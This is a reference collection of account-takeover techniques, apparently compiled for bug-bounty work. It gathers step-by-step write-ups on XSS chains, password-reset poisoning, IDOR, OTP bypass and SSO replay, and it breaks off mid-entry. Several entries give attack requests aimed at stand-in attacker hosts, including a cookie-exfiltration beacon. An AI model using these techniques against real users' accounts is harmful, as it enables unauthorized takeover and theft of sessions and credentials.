# Account Takeover — Techniques

112 step-by-step write-ups.

## From POST-Based XSS to Full Account Takeover

**Target:** Undisclosed web application (anonymized as "Target")

1. Sent a POST to /team/invite/accept with the firstname parameter carrying an unencoded markup payload and observed the value reflected into the HTML response.
2. Bypassed the WAF by HTML-entity-encoding the payload inside the attacker-controlled form (&#x61;&#x73;&#x22;&#x3e;...), so the browser decoded it while parsing and submitted the raw characters.
3. Confirmed JavaScript execution on the target origin despite the CSP by loading script from external test infrastructure and logging a proof marker.
4. Loaded /account/user in a hidden same-origin iframe so the page's CSRF-token initialization flow ran before any account-modification request.
5. Fetched GET /dashboard/api/userinfo from the injected script to read the victim's userId out of the authenticated session.
6. Sent a POST /graphql account-update mutation changing the victim's email address to an attacker-controlled mailbox.
7. Verified the new address via the controlled inbox, then used password recovery to complete takeover of the victim account.
Root cause: The server reflected attacker-controlled POST parameters into HTML without contextual output encoding, and the XSS was chainable with authenticated account-management mutations.

> Source: https://medium.com/@duckeg97/from-post-based-xss-to-full-account-takeover-73e6aba4e458

---

## Insufficient Session Expiration leads to Account Takeover via Password Change

**Target:** presentation platform (VDP program)

**Severity/Bounty:** High / P2 (report closed as duplicate)

1. Found the user profile page let a request carry another account's token, e.g. auth_token=abk193, and the victim's account name was changed successfully.
2. Decoded the token and saw it held user ID, username and email, but part of it was encrypted so the user_id could not simply be re-encoded.
3. Captured the token, logged out of the account, logged back in, then replayed the pre-logout token on the account-name change request - it still worked.
4. Repeated the same replay against the password change endpoint, swapping in the old post-logout token while the new password fields were submitted.
5. The password change succeeded with the stale token, with no old-password, 2FA or OTP requirement in the request.
6. Confirmed the old token stayed valid for more than 24 hours after logout, making the replay a permanent account takeover.

Root cause: Server never invalidated session tokens on logout or password change and the password change endpoint trusted only the presented token, with no old-password/2FA check.

> Source: https://medium.com/@xlr99/insufficient-session-expiration-leads-to-account-takeover-via-password-change-8ba38191df52

---

## **Predictable SSO / bearer cookies and staged login replay**

**Target:** N/A (reference: HACKTRICKS)

Some cross-application SSO stacks treat a client-visible cookie as a **bearer secret** and use it directly as the **server-side cache key** for the authenticated identity. If the value is generated from **low-entropy data** such as `System.currentTimeMillis()`, a sequential ID, or an encoded timestamp with no MAC/signature, the attacker only needs to predict the victim's login window and replay candidate values.

Quick triage:

- Inspect post-login cookies for **13-digit timestamps**, **sequential values**, or trivially encoded IDs.
- Review **product-specific overrides**: the shared framework may use a safe UUID generator while one SSO subclass replaces it with a predictable value.
- If the SSO resolver only runs for tickets claiming to come from **another integrated application**, try a **mismatched app tag / source-product cookie** to force the cross-product branch.

Typical exploitation pattern:

1. Send a request to a protected endpoint with the candidate ticket and the alternate-app tag.
2. If the ticket resolves, the first request may only **stage the victim identity in a new server-side session** and return an auto-submitting login form.
3. Replay the returned form or its equivalent auth endpoint (`/j_security_check`, SAML/OIDC bridge, custom login handler, etc.) because this **second step often establishes the authenticated principal**.
4. Confirm the takeover with a follow-up protected request (`200`) versus the normal login redirect (`302`).

```http
GET /protected.do HTTP/1.1
Host: target.tld
Cookie: CUSTOM_SSO_TICKET=<candidate>; CUSTOM_SSO_APP_TAG_NAME=<other-product>
```

Important constraints:

- The correct ticket may only work from the **victim's source IP**, shared NAT, internal foothold, or a path through a **trusted proxy**. Check whether proxy-trust settings let `X-Forwarded-For` override the recorded client IP.
- A **rolling throttle** on path + real source IP can make even a 1-second millisecond window (~1,000 candidates) slow to enumerate. Reuse the ideas in [Rate Limit Bypass](rate-limit-bypass.md), but remember that distributing guesses across random IPs will fail if only the victim's IP can produce a hit.
- Replacing predictable tokens with UUIDs stops unauthenticated guessing, but a separately stolen live cookie may still replay if the token remains a **pure bearer credential**. For generic cookie abuse patterns see [Cookies Hacking](hacking-with-cookies/README.md).

Safe detection tip: send an **impossible historical token** plus the **mismatched app tag** to a protected path and look for **branch-specific cleanup `Set-Cookie` headers** (forced cookie deletion / logout). That proves the cross-application SSO replay path is reachable without resolving a real victim session, but it does **not** prove the generator is still predictable.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## **QR / Cross-Device Login Flows**

**Target:** N/A (reference: HACKTRICKS)

Desktop QR login, TV/device-code login, wallet login, and "approve on your phone" flows are now common ATO surfaces. Treat `qrId`, `device_code`, approval handles, and polling session identifiers like password-reset tokens.

Common weaknesses to test:

- **Unbound browser session**: approving the flow authenticates a different browser than the one that created it.
- **Reusable QR / device codes**: the same code authenticates multiple browsers ("double login").
- **Predictable or attacker-controlled identifiers**: short, sequential, or client-generated `qrId` / `device_code` values can be brute-forced or replaced.
- **Weak approval context**: the mobile app doesn't show enough origin, device, or action details, making consent phishing and session swapping realistic.

Practical workflow:

1. Start the flow in the attacker browser and capture the polling/status endpoint.
2. Reuse the same `qrId` / `device_code` from a second browser or after the first login completes.
3. Swap browser/session identifiers between two accounts and check whether approval follows the **code** instead of the original session.
4. Try parallel polling/races and brute-forcing short QR identifiers.
5. If the platform supports wallet or passkey-based cross-device login, verify whether the handoff is rejected when the QR/device code is stale, already redeemed, or replayed from the wrong context.

From the defender side, current guidance is to require **short-lived one-time codes**, add **request-binding / extra confirmation data**, and where possible **prove device proximity**.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## **Unicode Normalization Issue**

**Target:** N/A (reference: HACKTRICKS)

1. The account of the intended victim `victim@gmail.com`
2. An account should be created using Unicode\
   for example: `vićtim@gmail.com`

As explained in [**this talk**](https://www.youtube.com/watch?v=CiIyaZ3x49c), the previous attack could also be done abusing third party identity providers:

- Create an account in the third party identity with similar email to the victim using some unicode character (`vićtim@company.com`).
  - The third party provider shouldn't verify the email
  - If the identity provider verifies the email, maybe you can attack the domain part like: `victim@ćompany.com` and register that domain and hope that the identity provider generates the ascii version of the domain while the victim platform normalize the domain name.
- Login via this identity provider in the victim platform who should normalize the unicode character and allow you to access the victim account.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Unicode/email parser disagreement

**Target:** N/A (reference: HACKTRICKS)

Normalization bugs don't only happen in the UI. Also compare how the **DB collation**, the **SMTP server**, and any **OAuth/OIDC provider** interpret the same mailbox:

1. The application looks up the attacker-controlled email using a **permissive collation** and matches the victim row.
2. The reset token, magic link, or federated identity is later bound to the **raw attacker-controlled Unicode address** instead of the canonical email stored in the DB.
3. The attacker receives the artifact or is logged in as the victim.

Practical checks:

- Intercept forgot-password, email-change, and invite flows and replace the victim email with a **confusable / Unicode** variant you control.
- If social login is supported, repeat the same idea with the **email returned by the IdP** during the callback.
- If the backend sends the email **taken from user input** instead of the **canonical address stored in the database**, the flow is usually exploitable.

For further details, refer to the document on Unicode Normalization:
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Trusted device cookies + batch API leakage

**Target:** N/A (reference: HACKTRICKS)

1. Identify a **trusted-device cookie** (`SameSite=None`, long-lived) used to relax recovery checks.
2. Find a **first-party endpoint** that returns that device ID in JSON (e.g., an OAuth `code` exchange returning `machine_id`) but is not readable cross-origin.
3. Use a **batch/chained API** that allows referencing earlier subresponses (`{result=name:$.path}`) and writing them to an attacker-visible sink (page post, upload-by-URL, etc.). Example with Facebook Graph API:
4. Load the batch URL in a hidden `<iframe>` so the victim sends the trusted-device cookie; the JSON-path reference copies `machine_id` into the attacker-controlled post even though the OAuth response is unreadable to the page.
5. Replay: set the stolen device cookie in a new session. Recovery now treats the browser as trusted, often exposing weaker “no email/phone” flows (e.g., automated document upload) to add an attacker email without the password or 2FA.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Response Manipulation

**Target:** N/A (reference: HACKTRICKS)

If the client reduces an authentication decision to a simple Boolean, test changing `false` to `true` as well as the status/body variants below. A secure server must enforce the decision independently of the client response.

1. **Code Manipulation**: The status code is altered to `200 OK`.
2. **Code and Body Manipulation**:
   - The status code is changed to `200 OK`.
   - The response body is modified to `{"success":true}` or an empty object `{}`.

These manipulation techniques are effective in scenarios where JSON is utilized for data transmission and receipt.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Security-question resets that trust client-supplied usernames

**Target:** N/A (reference: HACKTRICKS)

If an "update security questions" flow takes a `username` parameter even though the caller is already authenticated, you can overwrite any account's recovery data (including admins) because the backend typically runs `UPDATE ... WHERE user_name = ?` with your untrusted value. The pattern is:

1. Log in with a throwaway user and capture the session cookie.
2. Submit the victim username plus new answers via the reset form.
3. Immediately authenticate through the security-question login endpoint using the answers you just injected to inherit the victim's privileges.

```http
POST /reset.php HTTP/1.1
Host: file.era.htb
Cookie: PHPSESSID=<low-priv>
Content-Type: application/x-www-form-urlencoded

username=admin_ef01cab31aa&new_answer1=A&new_answer2=B&new_answer3=C
```

Anything gated by the victim's `$_SESSION` context (admin dashboards, dangerous stream-wrapper features, etc.) is now exposed without touching the real answers.

Enumerated usernames can then be targeted via the overwrite technique above or reused against ancillary services (FTP/SSH password spraying).
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Email uniqueness enforced at creation only org add user emai

**Target:** N/A (reference: LEARNED)

USER-SUPPLIED TECHNIQUE - trust tier OBSERVED (user confirmed it worked on a real target).

BROKEN INVARIANT: account/email identity uniqueness must be validated at EVERY binding point (creation AND modification), not only once at registration.

Scenario as confirmed:
1. Org panel 'Add user': adding an EXISTING email correctly fails ('user already exists') => a uniqueness check exists at the creation boundary.
2. Adding a user with a NEW, non-existing email succeeds; the actor gets full control of that new user (name, email and password all mutable).
3. Changing that NEW user's email to an ALREADY-EXISTING user's email (the victim) performs NO uniqueness check => the identity binds onto the existing victim account.
4. The actor now controls the victim identity inside the org (profile, email, password) => full takeover of the linked account/ownership.
Root cause: N/A (reference technique, no target context)

---

## Account Takeover via CSRF

**Target:** N/A (reference: PATT)

1. Create a payload for the CSRF, e.g: "HTML form with auto submit for a password change"
2. Send the payload
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Account Takeover via Cross Site Scripting

**Target:** N/A (reference: PATT)

1. Find an XSS inside the application or a subdomain if the cookies are scoped to the parent domain : `*.domain.com`
2. Leak the current **sessions cookie**
3. Authenticate as the user using the cookie
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Account Takeover via HTTP Request Smuggling

**Target:** N/A (reference: PATT)

Refer to **HTTP Request Smuggling** vulnerability page.

1. Use **smuggler** to detect the type of HTTP Request Smuggling (CL, TE, CL.TE)

    ```powershell
    git clone https://github.com/defparam/smuggler.git
    cd smuggler
    python3 smuggler.py -h
    ```

2. Craft a request which will overwrite the `POST / HTTP/1.1` with the following data:

    ```powershell
    GET http://[ATTACKER.DOMAIN.TLD]  HTTP/1.1
    X: 
    ```

3. Final request could look like the following

    ```powershell
    GET /  HTTP/1.1
    Transfer-Encoding: chunked
    Host: something.com
    User-Agent: Smuggler/v1.0
    Content-Length: 83

    0

    GET http://[ATTACKER.DOMAIN.TLD]  HTTP/1.1
    X: X
    ```

Hackerone reports exploiting this bug

* <https://hackerone.com/reports/737140>
* <https://hackerone.com/reports/771666>
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Account Takeover Through Password Reset Poisoning

**Target:** N/A (reference: PATT)

1. Intercept the password reset request in Burp Suite
2. Add or edit the following headers in Burp Suite : `Host: [ATTACKER.DOMAIN.TLD]`, `X-Forwarded-Host: [ATTACKER.DOMAIN.TLD]`
3. Forward the request with the modified header

    ```http
    POST https://example.com/reset.php HTTP/1.1
    Accept: */*
    Content-Type: application/json
    Host: [ATTACKER.DOMAIN.TLD]
    ```

4. Look for a password reset URL based on the *host header* like : `https://[ATTACKER.DOMAIN.TLD]/reset-password.php?token=TOKEN`
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## IDOR on API Parameters

**Target:** N/A (reference: PATT)

1. Attacker have to login with their account and go to the **Change password** feature.
2. Start the Burp Suite and Intercept the request
3. Send it to the repeater tab and edit the parameters : User ID/email

    ```powershell
    POST /api/changepass
    [...]
    ("form": {"email":"victim@email.com","password":"securepwd"})
    ```
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Password Reset Token Leak via Referrer

**Target:** N/A (reference: PATT)

1. Request password reset to your email address
2. Click on the password reset link
3. Don't change password
4. Click any 3rd party websites(e.g., Facebook, twitter)
5. Intercept the request in Burp Suite proxy
6. Check if the referer header is leaking password reset token.
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Password Reset via Username Collision

**Target:** N/A (reference: PATT)

1. Register on the system with a username identical to the victim's username, but with white spaces inserted before and/or after the username. e.g: `"admin "`
2. Request a password reset with your malicious username.
3. Use the token sent to your email and reset the victim password.
4. Connect to the victim account with the new password.

The platform CTFd was vulnerable to this attack.
See: [CVE-2020-7245](https://nvd.nist.gov/vuln/detail/CVE-2020-7245)
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## Email uniqueness enforced at creation only - org add-user email change lands on existing victim account (obser

**Target:** N/A (reference: own notes)

USER-SUPPLIED TECHNIQUE - trust tier OBSERVED (user confirmed it worked on a real target).

BROKEN INVARIANT: account/email identity uniqueness must be validated at EVERY binding point (creation AND modification), not only once at registration.

Scenario as confirmed:
1. Org panel 'Add user': adding an EXISTING email correctly fails ('user already exists') => a uniqueness check exists at the creation boundary.
2. Adding a user with a NEW, non-existing email succeeds; the actor gets full control of that new user (name, email and password all mutable).
3. Changing that NEW user's email to an ALREADY-EXISTING user's email (the victim) performs NO uniqueness check => the identity binds onto the existing victim account.
4. The actor now controls the victim identity inside the org (profile, email, password) => full takeover of the linked account/ownership.

Test template:
- Identity pair: attacker-controlled org admin + victim target (authorized test identities).
- Loop: add-user with a fresh unique email -> PATCH/profile -> change email to victim@email -> observe the binding response AND the actual control surface (password change, ownership, billing, notifications).
- Owner-side verification: confirm the victim identity's real state from the victim's own session tab (persisted state, not the response).
- Mirror fields: the same create-only uniqueness gap often repeats on phone numbers, usernames, org-internal IDs - test each.
- If the change-email step requires a password/2FA re-auth, the attack needs one re-auth round trip: still test whether the re-auth covers the EMAIL change at all.
Root cause: N/A (reference technique, no target context)

---

## Password Reset Feature — Password Reset Token Leak via Referrer

**Target:** N/A (reference: personal KB)

1. Request password reset to your email address
2. Click on the password reset link
3. Don't change password
4. Click any 3rd party websites(e.g., Facebook, twitter)
5. Intercept the request in Burp Suite proxy
6. Check if the referer header is leaking password reset token.

Root cause: N/A (reference technique, no target context)

---

## Leaking Password Reset Token

**Target:** N/A (reference: personal KB)

1. Trigger a password reset request using the API/UI for a specific email e.g: <test@mail.com>
2. Inspect the server response and check for `resetToken`
3. Then use the token in an URL like `https://example.com/v3/user/password/reset?resetToken=[THE_RESET_TOKEN]&email=[THE_MAIL]`

Root cause: N/A (reference technique, no target context)

---

## Account Takeover via Web Vulnerabilities — Account Takeover via Cross Site Scripting

**Target:** N/A (reference: personal KB)

1. Find an XSS inside the application or a subdomain if the cookies are scoped to the parent domain : `*.domain.com`
2. Leak the current **sessions cookie**
3. Authenticate as the user using the cookie

Root cause: N/A (reference technique, no target context)

---

## Account Takeover via Web Vulnerabilities — Account Takeover via CSRF

**Target:** N/A (reference: personal KB)

1. Create a payload for the CSRF, e.g: "HTML form with auto submit for a password change"
2. Send the payload

Root cause: N/A (reference technique, no target context)

---

## **Pre Account Takeover**

**Target:** N/A (reference: personal KB)

1. The victim's email should be used to sign up on the platform, and a password should be set (an attempt to confirm it should be made, although lacking access to the victim's emails might render this impossible).
2. One should wait until the victim signs up using OAuth and confirms the account.
3. It is hoped that the regular signup will be confirmed, allowing access to the victim's account.

Root cause: N/A (reference technique, no target context)

---

## Host Header Injection

**Target:** N/A (reference: personal KB)

1. The Host header is modified following a password reset request initiation.
2. The `X-Forwarded-For` proxy header is altered to `attacker.com`.
3. The Host, Referrer, and Origin headers are simultaneously changed to `attacker.com`.
4. After initiating a password reset and then opting to resend the mail, all three of the aforementioned methods are employed.

Root cause: N/A (reference technique, no target context)

---

## DigiLocker Account Takeover via Swappable digilockerid in the Mobile-Number Update Flow

**Target:** DigiLocker (India government digital document wallet)

**Severity/Bounty:** - (fixed, intern disclosure)

1. Start login with a phone number and intercept the POST response - it lists every account linked to that number with its digilockerid.
2. Proceed to the PIN/OTP page and choose "update mobile number"; an OTP goes to the UIDAI-linked number and after verification a form asks for the new number.
3. Intercept the new-number request: it carries a "user" parameter holding the digilockerid.
4. Replace your digilockerid with the victim's and forward - the victim's DigiLocker account becomes linked to your phone number.
5. Use the "Forgot PIN" flow (asks only for account, phone and Aadhaar-linked date of birth), repeat the digilockerid swap, reset the PIN and log in as the victim.
Root cause: The mobile-number update and forgot-PIN flows accepted a client-supplied digilockerid without checking it belonged to the authenticated session, letting any account be rebound to an attacker's phone and taken over.

> Source: https://medium.com/codechef-vit/sneaking-into-your-documents-how-i-hacked-digilocker-ae6dc44267fb

---

## IDOR Leaking google_id Enables Account Takeover Through the Google Login Flow

**Target:** unnamed web application with Google sign-in

1. Register and capture the profile API request; change the user `id` parameter to another user's ID.
2. Read the response: it returns profile fields including the private `google_id`.
3. Map the Google login flow — the app trusts a `google_id` value to bind the Google account to the local account.
4. Replay the Google login request with the victim's `google_id` (obtained in step 2) to authenticate as them.
5. Confirm takeover by loading the victim's profile and performing authenticated actions.
Root cause: The profile API returned the private google_id to any authenticated user, and the Google login flow trusted a client-supplied google_id for identity binding, letting an attacker authenticate as the victim.

> Source: https://medium.com/@D2Cy/how-sensitive-information-disclosure-can-lead-to-account-takeover-vulnerabilities-4d18d2a3711d

---

## HTML Injection in the First Name Field Poisons the Verification Email and Steals the Token

**Target:** unnamed web application

1. Register with an HTML payload in the "First Name" field; the value is rendered unsanitised in the verification email greeting.
2. Confirm HTML injection by rendering the received email.
3. Inject markup that rewrites the verification link (anchor/`<base>`/link-override payload) to point at an attacker-controlled host.
4. When the victim's verification email is rendered/clicked, the verification token is sent to the attacker.
5. Use the stolen token to complete verification on the victim's address — account takeover.
Root cause: The registration first-name value was interpolated into the verification email HTML without encoding, allowing an attacker to rewrite the verification link and capture the victim's token.

> Source: https://infosecwriteups.com/how-i-leveraged-html-injection-to-create-an-account-using-someone-elses-email-b80f83ab9465

---

## Password-Reset Link Poisoning via a Hidden Return Parameter Leads to Full ATO

**Target:** large e-commerce company (Demandware/SFCC)

1. Trigger a password reset and intercept the request in Burp.
2. Add a common prefix to every body parameter (`dwfrm_requestpassword_...`) and `=evil` at the end, then send the modified request.
3. Read the reset email: the link contains the injected `evil/` path — the vulnerable parameter is `dwfrm_requestpassword_return`.
4. Set that parameter to an attacker-controlled host so the victim's reset token is delivered to the attacker.
5. Use the captured token to reset the victim's password — full account takeover.
Root cause: The password-reset flow embedded a user-controlled return parameter into the emailed reset link without validation, so an attacker could point the link at their own server and capture the reset token.

> Source: https://m0uka.medium.com/full-account-takeover-at-one-of-the-largest-e-commerce-companies-8cf416e9dc7e

---

## Forced-Browsing 403 to 200 on the Email-Change Request Enables Account Takeover

**Target:** unnamed web application

1. Trigger the password reset; the response is 403 "Email and password combination are invalid".
2. In Burp, change the response status from 403 to 200 and forward — the client treats the flow as successful.
3. Apply the same trick to the email-change request: submit a new email and flip the 403 response to 200.
4. Confirm the account email actually changed server-side, then run password reset against the new email to take over the account.
Root cause: The application gated the email-change/password-reset outcome on the HTTP status code client-side while the server had already performed the state change, so rewriting 403 to 200 completed the flow.

> Source: https://medium.com/@CipherHawk/from-study-stress-to-critical-account-takeover-how-a-gym-break-and-a-little-curiosity-uncovered-a-d15cfc2e142b

---

## 0-Click Account Takeover — Reset Token Not Bound to the Email Parameter

**Target:** target.com (bug bounty)

1. Request a password-reset link for the victim's email (`victim@gmail.com`) so a victim token exists server-side.
2. Request a second reset link for your own account (`attacker@gmail.com`) and open the link you receive.
3. In the reset URL, change the `email` parameter to the victim's email — the URL looks like `/forget-password/token?email=...`.
4. Set a new password and submit: the update succeeds.
5. Log in as the victim with their email and the new password.
Root cause: Reset-token validation checked only that the token was valid, not that it belonged to the email in the request, so a token issued to the attacker's address could be replayed against the victim's email.

> Source: https://medium.com/@mos693570/0-click-ato-via-reset-password-weird-scenario-9afa4a88e413

---

## Response Manipulation Bypasses Login and OTP Checks — Mass Account Takeover (KSFE)

**Target:** KSFE Pravasi portal (online chit platform)

1. Start the account-recovery/login flow: it asks for a username and the linked phone number.
2. Submit a valid username with a random phone number; the response body is `38` (failure) instead of `9` (success).
3. Intercept the response and change `38` to `9` — the client proceeds to the OTP step.
4. Submit a random OTP; the response is `N` (invalid). Change it to `Y` and forward.
5. The flow completes and the password can be reset — account takeover for any username.
Root cause: The multi-step login flow's client-side validation was driven by response-body values (38/9, N/Y), so manipulating the responses skipped the username/phone match and OTP checks and allowed account takeover.

> Source: https://1-day.medium.com/an-idor-and-auth-bypass-that-led-to-mass-account-takeover-ksfe-db04cec8d730

---

## Email-Change Verification Bypass by Dropping the verificationToken Request

**Target:** private bug bounty program (email-change flow)

1. Trigger an email change and watch the new fix: the app calls `POST /user/api/verificationToken` with `{"userId":123456789,"tokenType":"CHANGE_EMAIL"}` to mail a verification link.
2. Intercept that request in Burp and DROP it, so no verification email is sent.
3. Navigate directly to `/profile/email/change` — the app still lets you through.
4. Change the email to the victim's/attacker's address without any verification link.
5. Confirm the change is applied and the account is taken over.
Root cause: The fix gated the email change on a client-triggered verification-token request that the client could simply drop; the server did not verify server-side that a token had been issued and confirmed before allowing the change.

> Source: https://medium.com/@cvjvqmmsm/easy-bug-how-i-uncovered-and-re-exploited-a-resolved-vulnerability-from-a-disclosed-report-ab2211a98b7b

---

## Registration Flaw — Case-Variant Email Plus Unthrottled OTP Enables ATO

**Target:** community-platform SaaS (external program)

1. Sign up with the victim's email in a different case, e.g. `victim@example.coM` — the duplicate-email check is case-sensitive, so no "already exists" error.
2. Note that addresses on the vendor's own domain skip the OTP entirely (sign up with `anything@company.com` to confirm).
3. For the victim address, the app sends an OTP with no rate limit and no expiry.
4. Brute-force the OTP at the verify endpoint (no lockout) until it is accepted.
5. Set a password and log in — the account resolves to the victim's real email, completing the takeover.
Root cause: The registration flow compared emails case-sensitively (allowing duplicate case-variant accounts), skipped verification for the vendor's own domain, and the OTP had neither rate limiting nor expiry, so verification could be brute-forced.

> Source: https://0d-amr.medium.com/account-takeover-how-i-gained-access-to-any-user-account-through-a-simple-registration-flaw-96f9f6bdc0ae

---

## Casino Affiliate Admin Dashboard Exposed on a 404 Subdomain, Plus Stored XSS and Upload RCE

**Target:** online casino (hackedcasino.com)

1. Enumerate subdomains: `subfinder -d hackedcasino.com -all | httpx -sc -td -location`; screenshot with Aquatone.
2. One host (`lp.hackedcasino.com`) returns 404 with no custom JS — fuzz it: `ffuf -w wordlist -u https://lp.hackedcasino.com/FUZZ -ac -recursion`.
3. Find `/admin` with no authentication — the affiliate landing-page dashboard (edit/delete/duplicate pages).
4. Create a landing page and inject XSS in a field; visiting the page executes JS for authenticated visitors (cookie theft).
5. Escalate further with file upload + path traversal to RCE.
Root cause: The affiliate landing-page admin dashboard was deployed on a forgotten subdomain without authentication, and its page fields were rendered without sanitisation, allowing stored XSS and upload/traversal RCE.

> Source: https://bug-abdelilah.medium.com/account-takover-of-an-online-casino-e13987835266

---

## OTP Bypass via Response Redirect Manipulation on a Forgot-Password Flow

**Target:** vulnerablewebsite.com (collegians portal)

1. Request a password reset and capture `POST /collegians/sms_code_validate` with `collegian_mobile` and `collegian_smsCode`.
2. Send a wrong OTP and read the response: it redirects to `/collegians/forget_password`.
3. Send the correct OTP (or any) and note the success redirect: `/collegians/create_password`.
4. Intercept the failed response and rewrite the redirect target to `/collegians/create_password`, then forward.
5. The app lets you set a new password for the phone number — takeover without the OTP.
Root cause: The OTP result was enforced by the redirect target in the response body, so changing the failure redirect to the create-password page bypassed SMS verification.

> Source: https://medium.com/@amirreza.marzban/account-takover-via-forget-password-4ec6514f29ee

---

## Email-Change Token Not Bound to the Email Parameter — Pre-Account Takeover

**Target:** app.target.com (bug bounty)

1. Enumerate subdomains (`subfinder`/`amass`/`sublist3r`), merge with `anew`, then filter live hosts with `httpx`.
2. Identify the subdomain with registration/login and test the email-change flow.
3. Request an email change and capture the confirmation link: `/email-link/weblogin/v7/account/newemail?email=<new>&token=<token>`.
4. Change the `email` parameter to an arbitrary attacker address, keeping the valid token, and send it.
5. The server accepts it and the account's email is changed without verifying the new address.
6. Trigger a password reset — the link now goes to the attacker's mailbox (account takeover).
Root cause: The email-change endpoint validated only the token, not the email it was issued for, so the `email` parameter could be swapped to any address and the account's email changed without verification.

> Source: https://medium.com/@dhananjay_00/how-i-discovered-an-email-change-vulnerability-leading-to-pre-account-takeover-p2-7e76e0002eef

---

## Chaining XSS with a non-HttpOnly Session Cookie for Account Takeover

**Target:** web application (ATO series case)

1. Find an XSS sink that renders in an authenticated area (stored/reflected).
2. Check the session cookie flags: if the session cookie lacks `HttpOnly`, it is readable from JavaScript.
3. Inject `new Image().src='https://attacker/?c='+document.cookie` (or a fetch beacon) through the XSS.
4. When a victim loads the page, their session cookie is exfiltrated to your collector.
5. Set the stolen cookie in your browser and reload — you are the victim (account takeover).
Root cause: The session cookie was issued without the HttpOnly flag, so any XSS on the origin could read and exfiltrate it, converting script execution into full account takeover.

> Source: https://xdead4f.medium.com/the-art-of-account-take-over-1-chaining-xss-and-non-httponly-session-cookie-8e474bc83e5c

---

## Pre-ATO via Passkey Setup That Skips Email Verification

**Target:** HackerOne program (large platform)

1. Attempt pre-account takeover: register the victim's email (unverified) and try to attach a social login — both Facebook and the platform block the link.
2. Pivot to the newly launched passkey feature.
3. Observe that setting up a passkey does not require verifying the email address.
4. Register the victim's email, then add a passkey to the unverified account from your authenticator.
5. When the victim registers later, the account already has the attacker's passkey bound — the attacker can log in with biometrics as the victim.
Root cause: Passkey enrollment did not require email verification, so an attacker could pre-register a victim's address and bind their own authenticator to it, retaining login access after the victim signs up.

> Source: https://medium.com/@mrasg/how-i-exploited-passkey-to-gain-unauthorized-access-and-takeover-invited-accounts-b8b4547ffe70

---

## Password-Reset Token Leaked in the Referrer Header

**Target:** bug bounty target (password reset)

**Severity/Bounty:** INR bounty (first payout)

1. Request a password-reset link for your own account and open it (the reset page URL contains the token).
2. Do NOT complete the reset — stay on the reset page.
3. Click any third-party link/asset on that page (Facebook, Twitter, an external image).
4. Intercept the outbound request in Burp and inspect the `Referer` header.
5. The full reset URL — including the token — is sent to the third party; the same happens when a victim opens the reset link and clicks an external link, letting the attacker read the token from the third party's logs.
Root cause: The reset-token page did not set a `Referrer-Policy`, so the full reset URL (with the token) was leaked in the `Referer` header to any external resource the user's browser requested.

> Source: https://osintteam.blog/my-first-bounty-of-37c2d40cbdd9

---

## HTML injection in a newsletter form escalated to account takeover

**Target:** Bug bounty target (consumer electronics vendor, redacted)

**Severity/Bounty:** Not stated ($$$ per title)

1. Subscribe to the site newsletter using an HTML payload in the first/last name fields.
2. Confirm the payload renders unescaped in the confirmation email the site sends (and in any staff-facing subscriber list).
3. Swap in a payload that renders a credential-harvesting form or an attacker link inside the trusted email template.
4. A staff member or admin opening the email submits credentials or clicks through, giving the attacker the account.
5. Also try breaking out of the email template to control the whole message body and sender branding.
Root cause: Subscriber-supplied name fields are templated into HTML email without encoding, so the mail client renders attacker markup in a trusted-sender context.

> Source: https://infosecwriteups.com/htmli-to-ato-leads-to-bounty-9725cb23a67c

---

## Open redirect on the login page leaks the SSO token for account takeover

**Target:** api.redacted.br (Brazilian college system)

**Severity/Bounty:** Not stated

1. Inspect the login flow: `GET /account/?app=system&redirect=https://google.com` returns a token; the server then validates it and creates the session.
2. The `redirect` parameter accepts any external URL and is applied right after authentication.
3. Point it at an attacker server and send the crafted login link to a victim.
4. The victim logs in through the infected link; the initial auth token is sent to the attacker's server.
5. Exchange the captured token in Burp to obtain the victim's session.
Root cause: The post-login redirect is not restricted to same-origin paths, and the auth token travels through the redirect URL instead of being bound to the session cookie.

> Source: https://snizi.medium.com/abusing-open-redirects-to-get-an-account-takeover-b1f5c2585dd8

---

## Account takeover by reusing the email-verification link, which is just the user ID

**Target:** Private bug bounty program (team app)

**Severity/Bounty:** Not stated

1. Copy the email-verification link from your inbox: `.../verify?token=<uuid>`.
2. Open it in a private window - it still works, so the token is neither single-use nor expiring.
3. Search the token in Burp: it is the user's ID, not a random secret.
4. The team page's API returns the userId of every member, so collect them and swap the token to open each user's dashboard - every employee account is reachable.
Root cause: The verification token is the user identifier itself, is reusable and never bound to a one-time verification state, so anyone who learns a userId can authenticate as that user.

> Source: https://infosecwriteups.com/accidental-account-takeover-4301b56f4fb2

---

## Onboarding API flaw: community id and user email in the body give org and admin takeover

**Target:** Private bug bounty program (portal.example.com)

**Severity/Bounty:** Not stated

1. Capture the onboarding call: `POST /some_ajax/create_event_flow` with `{"methodName":"onboard","params":{"user_params":{"name","email","password"},"community_params":{"name","slug","c_id":683,...}}}`.
2. `c_id` is the target community's identifier and `user_params.email` is fully attacker-controlled.
3. Change `c_id` to the victim organisation's id and set the email/password to the victim admin's address and a password you choose.
4. The flow creates or rebinds that user inside the target community - org and admin account takeover.
Root cause: The onboarding endpoint accepts the target community id and the user's email/password from the request body and performs no check that the caller may create users in that community.

> Source: https://mr23r0.medium.com/code-flaws-leads-to-org-admin-account-takeover-ad9515a96eab

---

## AWS Cognito custom-auth account takeover by answering the challenge with your own IdToken

**Target:** Bug bounty program using Amazon Cognito

**Severity/Bounty:** Not stated

1. The app uses a Cognito user pool with a `CUSTOM_CHALLENGE` flow: `InitiateAuth` returns a challenge plus a `Session`.
2. Start authentication for the victim's username (`USERNAME`) to obtain their challenge `Session`.
3. Send `RespondToAuthChallenge` with `ChallengeName: CUSTOM_CHALLENGE`, `USERNAME: <victim>`, `ANSWER: <your own valid IdToken>` and the victim's `Session`.
